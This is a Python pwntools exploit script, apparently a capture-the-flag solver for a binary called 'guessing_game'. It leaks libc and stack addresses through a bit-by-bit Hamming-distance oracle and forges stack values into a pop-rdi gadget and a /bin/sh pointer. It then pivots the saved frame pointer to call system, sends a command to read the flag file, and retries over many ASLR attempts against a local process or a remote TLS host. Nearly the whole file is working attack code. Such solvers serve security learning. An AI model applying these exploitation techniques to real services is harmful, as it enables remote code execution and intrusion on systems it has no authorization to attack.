#!/usr/bin/env python3
import os
import re
import select
import socket
import ssl
import struct
import subprocess
import sys
import time
import ctypes

from pwn import context, process, remote


CHALLENGE_DIR = os.path.dirname(os.path.realpath(__file__))
LOADER_PATH = os.path.join(CHALLENGE_DIR, "ld-linux-x86-64.so.2")
BINARY_PATH = os.path.join(CHALLENGE_DIR, "guessing_game")
LIBC_PATH = os.path.join(CHALLENGE_DIR, "libc.so.6")


MARKER = b"Choice: "
LIBC_START_MAIN_RET = 0x29CA8
LIBC_LEAK_INDEX = int(os.environ.get("LIBC_LEAK_INDEX", "21"), 0)
STACK_LEAK_INDEX = (
    int(os.environ["STACK_LEAK_INDEX"], 0)
    if "STACK_LEAK_INDEX" in os.environ
    else None
)
LIBC_LEAK_ADJUST = int(
    os.environ.get(
        "LIBC_LEAK_ADJUST",
        hex(LIBC_START_MAIN_RET),
    ),
    0,
)
ONE_GADGET_POSIX_SPAWN = int(os.environ.get("OG_OFFSET", "0xFB0A2"), 0)
UNALIGNED_PIVOT = os.environ.get("UNALIGNED_PIVOT", "0") == "1"
CORRECT_MASK_PIVOT = os.environ.get("CORRECT_MASK_PIVOT", "0") == "1"
FIRST_GADGET_OFFSET = os.environ.get("FIRST_OFFSET")
FINAL_VALUE = os.environ.get("FINAL_VALUE")
FINAL_OFFSET = os.environ.get("FINAL_OFFSET")
FINAL_INDEX = int(os.environ.get("FINAL_INDEX", "0"), 0)


class ProcessTube:
    def __init__(self):
        env = os.environ.copy()

        def allow_debugger():
            # PR_SET_PTRACER_ANY, useful only for local GDB inspection.
            ctypes.CDLL(None).prctl(0x59616D61, -1, 0, 0, 0)

        self.proc = subprocess.Popen(
            ["./ld-linux-x86-64.so.2", "--library-path", ".", "./guessing_game"],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            env=env,
            preexec_fn=allow_debugger,
        )
        self.fd = self.proc.stdout.fileno()
        self.buf = bytearray()

    def send(self, data):
        self.proc.stdin.write(data)
        self.proc.stdin.flush()

    def recv_chunk(self, timeout=None):
        ready, _, _ = select.select([self.fd], [], [], timeout)
        if not ready:
            return b""
        data = os.read(self.fd, 65536)
        if not data:
            raise EOFError(bytes(self.buf))
        return data

    def recv_until(self, marker):
        while True:
            pos = self.buf.find(marker)
            if pos >= 0:
                end = pos + len(marker)
                result = bytes(self.buf[:end])
                del self.buf[:end]
                return result
            self.buf += self.recv_chunk()

    def recv_until_prompt_count(self, count):
        while self.buf.count(MARKER) < count:
            self.buf += self.recv_chunk()
        result = bytes(self.buf)
        self.buf.clear()
        return result

    def close(self):
        self.proc.kill()


class SocketTube:
    def __init__(self, host, port):
        raw = socket.create_connection((host, port), timeout=10)
        if os.environ.get("SSL", "1") != "0":
            context = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            self.sock = context.wrap_socket(raw, server_hostname=host)
        else:
            self.sock = raw
        self.sock.settimeout(10)
        self.buf = bytearray()

    def send(self, data):
        self.sock.sendall(data)

    def recv_chunk(self, timeout=None):
        old_timeout = self.sock.gettimeout()
        self.sock.settimeout(timeout)
        try:
            data = self.sock.recv(65536)
        finally:
            self.sock.settimeout(old_timeout)
        if not data:
            raise EOFError(bytes(self.buf))
        return data

    def recv_until(self, marker):
        while True:
            pos = self.buf.find(marker)
            if pos >= 0:
                end = pos + len(marker)
                result = bytes(self.buf[:end])
                del self.buf[:end]
                return result
            self.buf += self.recv_chunk()

    def recv_until_prompt_count(self, count):
        while self.buf.count(MARKER) < count:
            self.buf += self.recv_chunk()
        result = bytes(self.buf)
        self.buf.clear()
        return result

    def close(self):
        self.sock.close()


# pwntools-backed tubes.  These definitions intentionally shadow the small
# raw-socket wrappers above, so the exploit uses the user's pwntools venv for
# both local process and TLS remote connections.
context.log_level = os.environ.get("PWNLIB_LOG_LEVEL", "error")


class ProcessTube:
    def __init__(self):
        env = {
            key.encode(): value.encode()
            for key, value in os.environ.items()
        }
        env.pop(b"LD_PRELOAD", None)
        env.pop(b"LD_LIBRARY_PATH", None)
        self.proc = process(
            [
                LOADER_PATH.encode(),
                b"--library-path",
                CHALLENGE_DIR.encode(),
                BINARY_PATH.encode(),
            ],
            env=env,
        )
        self.io = self.proc
        self.buf = bytearray()

    def send(self, data):
        self.io.send(data)

    def recv_chunk(self, timeout=None):
        wait = 10 if timeout is None else timeout
        data = self.io.recv(timeout=wait)
        if not data:
            raise TimeoutError("local process produced no data before timeout")
        return data

    def recv_until(self, marker):
        while True:
            pos = self.buf.find(marker)
            if pos >= 0:
                end = pos + len(marker)
                result = bytes(self.buf[:end])
                del self.buf[:end]
                return result
            self.buf += self.recv_chunk()

    def recv_until_prompt_count(self, count):
        while self.buf.count(MARKER) < count:
            self.buf += self.recv_chunk()
        result = bytes(self.buf)
        self.buf.clear()
        return result

    def close(self):
        self.io.close()


class SocketTube:
    def __init__(self, host, port):
        self.timeout = float(os.environ.get("IO_TIMEOUT", "30"))
        tls = os.environ.get("SSL", "1") != "0"
        if tls:
            tls_context = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            tls_context.check_hostname = False
            tls_context.verify_mode = ssl.CERT_NONE
        else:
            tls_context = None
        self.io = remote(
            host,
            port,
            ssl=tls,
            ssl_context=tls_context,
            timeout=self.timeout,
        )
        self.sock = self.io
        self.buf = bytearray()

    def send(self, data):
        self.io.send(data)

    def recv_chunk(self, timeout=None):
        wait = self.timeout if timeout is None else timeout
        data = self.io.recv(timeout=wait)
        if not data:
            raise TimeoutError("remote produced no data before timeout")
        return data

    def recv_until(self, marker):
        while True:
            pos = self.buf.find(marker)
            if pos >= 0:
                end = pos + len(marker)
                result = bytes(self.buf[:end])
                del self.buf[:end]
                return result
            self.buf += self.recv_chunk()

    def recv_until_prompt_count(self, count):
        while self.buf.count(MARKER) < count:
            self.buf += self.recv_chunk()
        result = bytes(self.buf)
        self.buf.clear()
        return result

    def close(self):
        self.io.close()


def parse_distance(response):
    if b"Correct!\n" in response:
        return 0
    match = re.search(rb"Wrong, you got (\d+) bits wrong", response)
    if not match:
        raise RuntimeError("could not parse response: " + repr(response[-300:]))
    return int(match.group(1))


def make_probe_queries():
    queries = []
    # Index 21 leaks main's libc return.  The stack word at index 22 is
    # recovered separately and is main_rbp+0x100, avoiding the attempted-mask
    # bit that querying index 18 would leave behind.
    for index in (LIBC_LEAK_INDEX,):
        queries.append((index, 0))
        queries.extend((index, 1 << bit) for bit in range(48))
    return queries


def recover_word(responses):
    distances = [parse_distance(response) for response in responses]
    baseline = distances[0]
    value = 0
    for bit, distance in enumerate(distances[1:]):
        if distance == baseline - 1:
            value |= 1 << bit
        elif distance != baseline + 1:
            raise RuntimeError(
                f"oracle mismatch at bit {bit}: baseline={baseline}, distance={distance}, "
                f"response={responses[bit + 1]!r}"
            )
    return value


def recover_word_around(responses, base, width=48):
    distances = [parse_distance(response) for response in responses]
    baseline = distances[0]
    value = 0
    for bit, distance in enumerate(distances[1:width + 1]):
        # The probe toggles a bit of the all-ones (or other fixed) guess.
        # A decrease means the target bit is zero; an increase means one.
        if distance == baseline - 1:
            pass
        elif distance == baseline + 1:
            value |= 1 << bit
        else:
            raise RuntimeError(
                f"oracle mismatch around {base:#x} at bit {bit}: "
                f"baseline={baseline}, distance={distance}"
            )
    return value


def recover_index_words(tube, indices):
    """Use the Hamming oracle to recover local_98[index] for each index."""
    base = 0xffffffffffffffff
    indices = list(dict.fromkeys(indices))
    queries = []
    widths = {}
    for index in indices:
        # rand() answers are 31-bit values and ordinary pointers are below
        # bit 48.  These three caller-frame words are stack canaries/random
        # words, however, so they must be recovered in full.
        width = 31 if index < 10 else 64 if index in {27, 32, 33} else 48
        widths[index] = width
        queries.append((index, base))
        queries.extend((index, base ^ (1 << bit)) for bit in range(width))
    configured_batch = os.environ.get("QUERY_BATCH")
    if configured_batch is not None:
        batch_size = max(1, int(configured_batch, 0))
    else:
        # The remote service is behind a PTY with a small canonical input
        # buffer.  Small batches prevent dropped lines; local pipes can use
        # the whole recovery set at once.
        batch_size = 4 if isinstance(tube, SocketTube) else len(queries)
    responses = []
    for start in range(0, len(queries), batch_size):
        batch = queries[start:start + batch_size]
        tube.send(b"".join(
            b"1\n" + str(index).encode() + b"\n" + str(value).encode() + b"\n"
            for index, value in batch
        ))
        output = tube.recv_until_prompt_count(len(batch))
        parts = output.split(MARKER)
        responses.extend(parts[:len(batch)])
    if len(responses) != len(queries):
        raise RuntimeError(
            f"oracle response count mismatch: {len(responses)} != {len(queries)}"
        )
    if os.environ.get("DEBUG_PARSE"):
        print(f"[debug] second parts={len(parts)} queries={len(queries)}", file=sys.stderr)
        print(f"[debug] p0={responses[0][:100]!r}", file=sys.stderr)
        print(f"[debug] p1={responses[1][:100]!r}", file=sys.stderr)
    recovered = {}
    cursor = 0
    for index in indices:
        if os.environ.get("DEBUG_PARSE"):
            print(f"[debug] recovering index={index}", file=sys.stderr)
        width = widths[index]
        recovered[index] = recover_word_around(
            responses[cursor:cursor + width + 1],
            base,
            width,
        )
        cursor += width + 1
    return recovered


def legacy_run():
    host = os.environ.get("HOST")
    port = int(os.environ.get("PORT", "1337"))
    tube = SocketTube(host, port) if host else ProcessTube()

    queries = make_probe_queries()
    batch = b"".join(
        b"1\n" + str(index).encode() + b"\n" + str(value).encode() + b"\n"
        for index, value in queries
    )
    tube.send(batch)

    # One initial prompt plus one prompt after each query.
    output = tube.recv_until_prompt_count(len(queries) + 1)
    parts = output.split(MARKER)
    responses = parts[1 : len(queries) + 1]

    libc_return = recover_word(responses[:49])
    stack_leak = recover_index_words(tube, [STACK_LEAK_INDEX])[STACK_LEAK_INDEX]
    main_rbp = stack_leak - 0x100 if STACK_LEAK_INDEX == 22 else stack_leak
    challenge_rbp = main_rbp - 0x10
    libc_base = libc_return - LIBC_LEAK_ADJUST
    one_gadget = libc_base + ONE_GADGET_POSIX_SPAWN
    if FIRST_GADGET_OFFSET in ("AUTO_RET", "AUTO_POP_RDI"):
        final_target = (
            libc_base + int(FINAL_OFFSET, 0)
            if FINAL_OFFSET is not None
            else one_gadget
        )
        mask_target = (
            libc_base + 0x1A5EA4
            if FIRST_GADGET_OFFSET == "AUTO_POP_RDI"
            else final_target
        )
        with open(LIBC_PATH, "rb") as libc_file:
            libc_bytes = libc_file.read()
        pattern = b"\x5f\xc3" if FIRST_GADGET_OFFSET == "AUTO_POP_RDI" else b"\xc3"
        candidates = [
            off for off in range(0x28400, 0x18B000)
            if (
                libc_bytes[off:off + len(pattern)] == pattern
                and (
                    libc_base + off
                    if FIRST_GADGET_OFFSET == "AUTO_RET"
                    else libc_base + off
                    ) & ~mask_target == 0
            )
        ]
        if not candidates:
            raise RuntimeError("no ret gadget address is a bit-subset of final target")
        first_gadget = libc_base + candidates[0]
    else:
        first_gadget = (
            libc_base + int(FIRST_GADGET_OFFSET, 0)
            if FIRST_GADGET_OFFSET else one_gadget
        )
    if os.environ.get("DEBUG_STACK22"):
        print(f"[debug] stack leak index={STACK_LEAK_INDEX} value={stack_leak:#x}")

    if CORRECT_MASK_PIVOT:
        # P=R-0x48 makes [P+8] be local_48, the correct-answer mask.
        # Recover the stack words needed to answer each set bit exactly,
        # then build local_48 into the one-gadget address.
        gadget_bits = [bit for bit in range(48) if first_gadget & (1 << bit)]
        # Indices 12..15 alias the fields being written by the current
        # question, so their value is query-dependent.  Indices 10 and 11
        # alias the two masks and are also changing.  Supply those values
        # directly below; recover only stable stack words here.
        dynamic = {10, 11, 12, 13, 14, 15, 17, 18, LIBC_LEAK_INDEX, STACK_LEAK_INDEX}
        stable_bits = [bit for bit in gadget_bits if bit not in dynamic]
        words = recover_index_words(tube, stable_bits)
        if os.environ.get("DEBUG_PARSE"):
            print(f"[debug] recovered words={{{', '.join(f'{k}: {v:#x}' for k, v in words.items())}}}", file=sys.stderr)
        attempted_mask = (1 << LIBC_LEAK_INDEX) | (1 << STACK_LEAK_INDEX)
        for index in stable_bits:
            attempted_mask |= 1 << index
        if 11 in gadget_bits:
            # Index 11 aliases attempted-mask itself.  Recover its current
            # full qword after the probe phase so any incidental state is
            # reflected exactly before answering index 11.
            attempted_mask = recover_index_words(tube, [11])[11]
        known_words = {
            10: 0,
            12: 0,
            13: 1,
            14: 14,
            15: 1 << 15,
            17: 10,
            18: main_rbp,
            LIBC_LEAK_INDEX: libc_return,
            22: stack_leak if STACK_LEAK_INDEX == 22 else main_rbp + 0x100,
            STACK_LEAK_INDEX: stack_leak,
        }
        known_words.update(words)
        if os.environ.get("PAUSE_BEFORE_SET") and isinstance(tube, ProcessTube):
            print(f"[+] child pid before set = {tube.proc.pid}", flush=True)
            time.sleep(15)
        set_queries = []
        correct_mask = 0
        for bit in gadget_bits:
            if bit == 10:
                answer = correct_mask
            elif bit == 11:
                answer = attempted_mask
            else:
                answer = known_words[bit]
            set_queries.append((bit, answer))
            attempted_mask |= 1 << bit
            correct_mask |= 1 << bit
        tube.send(b"".join(
            b"1\n" + str(index).encode() + b"\n" + str(value).encode() + b"\n"
            for index, value in set_queries
        ))
        set_output = tube.recv_until_prompt_count(len(set_queries))
        set_parts = set_output.split(MARKER)
        set_responses = set_parts[:len(set_queries)]
        if os.environ.get("DEBUG_PARSE"):
            print(f"[debug] set parts={len(set_parts)} queries={len(set_queries)}", file=sys.stderr)
            for (index, answer), response in zip(set_queries, set_responses):
                print(f"[debug] set index={index} answer={answer:#x} result={response!r}", file=sys.stderr)
        wrong = [
            index for (index, _), response in zip(set_queries, set_responses)
            if parse_distance(response) != 0
        ]
        if wrong:
            print(f"[-] correct-mask answers failed for indices: {wrong}", file=sys.stderr)
        pivot_delta = -0x10
        pivot_rbp = challenge_rbp - 0x48
        # With a first gadget, B (attempted mask) is consumed as its data
        # and C (the final Value field) is the next RIP.
        if FINAL_OFFSET is not None:
            value = libc_base + int(FINAL_OFFSET, 0)
        else:
            value = int(FINAL_VALUE, 0) if FINAL_VALUE is not None else (
                one_gadget if FIRST_GADGET_OFFSET else 0
            )
        print(f"[+] correct-mask bits = {gadget_bits}")
    elif UNALIGNED_PIVOT:
        # P = challenge_rbp-0x38+1 makes the qword at [P+8] start at
        # value[1].  Thus value byte 0 is discarded, while bytes 1..7
        # independently form the return address.  The qword at [P]
        # starts at attempted_mask[1], so its bytes 1..7 can form a
        # writable stack rbp for a one-gadget constraint.
        pivot_delta = 1
        writable_rbp = (challenge_rbp & ~0x3fff) | 0x2400
        mask_target = ((writable_rbp << 8) & 0xffffffffffffffff)
        # The leak queries necessarily set these two bits in attempted_mask.
        mask_target |= (1 << 18) | (1 << 21)
        mask_queries = [
            (bit, 0) for bit in range(64) if mask_target & (1 << bit)
        ]
        tube.send(b"".join(
            b"1\n" + str(index).encode() + b"\n0\n"
            for index, value in mask_queries
        ))
        tube.recv_until_prompt_count(len(mask_queries))
        value = (one_gadget & 0x00ffffffffffffff) << 8
        print(f"[+] unaligned rbp = {writable_rbp:#x}")
        print(f"[+] mask target   = {mask_target:#x}")
    else:
        pivot_delta = 0
        value = one_gadget

    # Allow stack-layout experiments while debugging one-gadgets.  The
    # exploit normally uses the layout selected above; this override is
    # intentionally local and will be removed from the final solver.
    if os.environ.get("PIVOT_DELTA") is not None:
        pivot_delta = int(os.environ["PIVOT_DELTA"], 0)
    pivot_rbp = challenge_rbp - 0x38 + pivot_delta

    print(f"[+] main rbp      = {main_rbp:#x}")
    print(f"[+] challenge rbp = {challenge_rbp:#x}")
    print(f"[+] libc return   = {libc_return:#x}")
    print(f"[+] libc base     = {libc_base:#x}")
    print(f"[+] one-gadget    = {one_gadget:#x}")
    if FIRST_GADGET_OFFSET:
        print(f"[+] first gadget  = {first_gadget:#x}")

    # Value is stored at challenge_rbp-0x30. The final index 0 is valid,
    # while the value is used as the first return address after the pivot.
    tube.send(b"1\n" + str(FINAL_INDEX).encode() + b"\n" + str(value).encode() + b"\n")
    tube.recv_until(MARKER)
    tube.send(b"0\n")
    tube.recv_until(b"Submit your email here")

    if os.environ.get("PAUSE_BEFORE_PIVOT") and isinstance(tube, ProcessTube):
        print(f"[+] child pid     = {tube.proc.pid}", flush=True)
        time.sleep(15)

    # submit() copies seven bytes over its saved RBP. The terminating NUL
    # written by fgets supplies the eighth byte.
    tube.send(struct.pack("<Q", pivot_rbp)[:7])
    time.sleep(0.2)
    try:
        tube.send(b"cat /app/flag.txt 2>/dev/null || cat flag.txt\n")
    except (BrokenPipeError, OSError):
        print("[-] process closed after pivot", file=sys.stderr)
        return

    data = bytearray()
    deadline = time.time() + 3
    while time.time() < deadline:
        try:
            chunk = tube.recv_chunk(max(0, deadline - time.time()))
        except (EOFError, OSError, socket.timeout):
            break
        if not chunk:
            break
        data += chunk
    sys.stdout.buffer.write(data)
    sys.stdout.flush()


def _pop_rdi_offsets():
    with open(LIBC_PATH, "rb") as libc_file:
        libc = libc_file.read()
    return [
        off for off in range(0x28400, 0x18B000)
        if libc[off:off + 2] == b"\x5f\xc3"
    ]


POP_RDI_OFFSETS = _pop_rdi_offsets()


def exploit_once(tube):
    """Run one ASLR attempt and return post-exploit output."""
    queries = make_probe_queries()
    tube.send(b"".join(
        b"1\n" + str(index).encode() + b"\n" + str(value).encode() + b"\n"
        for index, value in queries
    ))
    output = tube.recv_until_prompt_count(len(queries) + 1)
    parts = output.split(MARKER)
    leak_word = recover_word(parts[1 : len(queries) + 1][:49])
    libc_base = leak_word - LIBC_LEAK_ADJUST
    libc_return = libc_base + LIBC_START_MAIN_RET

    # The attempted-answer mask is used as pop-rdi's argument.  Make it the
    # address of libc's /bin/sh string, and choose a pop-rdi address whose
    # set bits are a subset of that pointer.
    command = libc_base + 0x1A5EA4
    if not (command & (1 << LIBC_LEAK_INDEX)):
        raise RuntimeError("libc leak bit is absent from /bin/sh")
    candidates = [
        libc_base + off for off in POP_RDI_OFFSETS
        if (libc_base + off) & ~command == 0
    ]
    if not candidates:
        raise RuntimeError("no pop-rdi address is a subset of /bin/sh")
    first_gadget = candidates[0]

    # Use index 22 where possible; if that ASLR bit is zero, index 18 leaks
    # main_rbp directly and still fits the same attempted-mask construction.
    stack_index = STACK_LEAK_INDEX
    if stack_index is None:
        if command & (1 << 22):
            stack_index = 22
        elif command & (1 << 18):
            stack_index = 18
        else:
            raise RuntimeError("no usable stack-leak bit is present")
    if not (command & (1 << stack_index)):
        raise RuntimeError("selected stack-leak bit is absent from /bin/sh")
    stack_leak = recover_index_words(tube, [stack_index])[stack_index]
    main_rbp = stack_leak - 0x100 if stack_index == 22 else stack_leak
    challenge_rbp = main_rbp - 0x10

    gadget_bits = [bit for bit in range(48) if first_gadget & (1 << bit)]
    dynamic = {10, 11, 12, 13, 14, 15, 17, 18, 22,
               LIBC_LEAK_INDEX, stack_index}
    stable_bits = [bit for bit in gadget_bits if bit not in dynamic]
    words = recover_index_words(tube, stable_bits) if stable_bits else {}

    # Probe every /bin/sh bit that is not already in the first gadget.  An
    # index+64 alias sets the desired bit in attempted_mask but reads above
    # the challenge frame, avoiding the self-referential aliases 10..15.
    target_bits = [bit for bit in range(48) if command & (1 << bit)]
    extra_bits = [
        bit for bit in target_bits
        if bit not in gadget_bits and bit not in (LIBC_LEAK_INDEX, stack_index)
    ]
    if extra_bits:
        recover_index_words(tube, [64 + bit for bit in extra_bits])

    attempted_mask = (1 << LIBC_LEAK_INDEX) | (1 << stack_index)
    for bit in stable_bits + extra_bits:
        attempted_mask |= 1 << bit
    if 11 in gadget_bits:
        # local_98[11] aliases attempted_mask, so recover its live value after
        # all probe batches and before setting the correct bits.
        attempted_mask = recover_index_words(tube, [11])[11]

    known_words = {
        10: 0,
        12: 0,
        13: 1,
        14: 14,
        15: 1 << 15,
        17: 10,
        18: main_rbp,
        21: libc_return,
        22: stack_leak if stack_index == 22 else main_rbp + 0x100,
        LIBC_LEAK_INDEX: leak_word,
        stack_index: stack_leak,
    }
    known_words.update(words)

    # At P=R-0x48, qword 1 is correct_mask, qword 2 is attempted_mask, and
    # qword 3 is the final Value field.  Build correct_mask to first_gadget.
    correct_mask = 0
    set_queries = []
    for bit in gadget_bits:
        if bit == 10:
            answer = correct_mask
        elif bit == 11:
            answer = attempted_mask
        else:
            answer = known_words[bit]
        set_queries.append((bit, answer))
        correct_mask |= 1 << bit
        attempted_mask |= 1 << bit

    tube.send(b"".join(
        b"1\n" + str(index).encode() + b"\n" + str(value).encode() + b"\n"
        for index, value in set_queries
    ))
    set_output = tube.recv_until_prompt_count(len(set_queries))
    set_responses = set_output.split(MARKER)[:len(set_queries)]
    set_wrong = [
        (index, answer, parse_distance(response))
        for (index, answer), response in zip(set_queries, set_responses)
        if parse_distance(response) != 0
    ]
    if set_wrong:
        if os.environ.get("DEBUG"):
            print(
                f"[-] first={first_gadget:#x} command={command:#x} "
                f"stack_index={stack_index} wrong={set_wrong}",
                file=sys.stderr,
            )
        raise RuntimeError("failed to build correct_mask")
    if attempted_mask != command:
        raise RuntimeError(
            f"attempted mask {attempted_mask:#x} != /bin/sh {command:#x}"
        )

    # system's address goes in qword 3.  Index 2 is a /bin/sh bit; using the
    # high libc address as its value cannot accidentally answer rand().
    system = libc_base + 0x53110
    tube.send(b"1\n2\n" + str(system).encode() + b"\n")
    tube.recv_until(MARKER)
    tube.send(b"0\n")
    tube.recv_until(b"Submit your email here")

    pivot = challenge_rbp - 0x48
    tube.send(struct.pack("<Q", pivot)[:7])
    time.sleep(0.2)
    tube.send(b"cat /app/flag.txt 2>/dev/null || cat flag.txt\n")

    data = bytearray()
    deadline = time.time() + 5
    while time.time() < deadline:
        try:
            chunk = tube.recv_chunk(max(0.01, deadline - time.time()))
        except (EOFError, OSError, socket.timeout):
            break
        if not chunk:
            break
        data += chunk
    return bytes(data)


def run():
    host = os.environ.get("HOST")
    port = int(os.environ.get("PORT", "1337"))
    attempts = int(os.environ.get("ATTEMPTS", "200"))
    for attempt in range(1, attempts + 1):
        tube = SocketTube(host, port) if host else ProcessTube()
        try:
            data = exploit_once(tube)
            if b"brunner{" in data.lower():
                print(f"[+] solved on attempt {attempt}", file=sys.stderr)
                sys.stdout.buffer.write(data)
                sys.stdout.flush()
                return
        except (EOFError, OSError, RuntimeError, ValueError, socket.timeout) as exc:
            if os.environ.get("DEBUG"):
                print(f"[-] attempt {attempt}: {exc}", file=sys.stderr)
        finally:
            tube.close()
    raise RuntimeError(f"no compatible ASLR attempt in {attempts} tries")


if __name__ == "__main__":
    run()
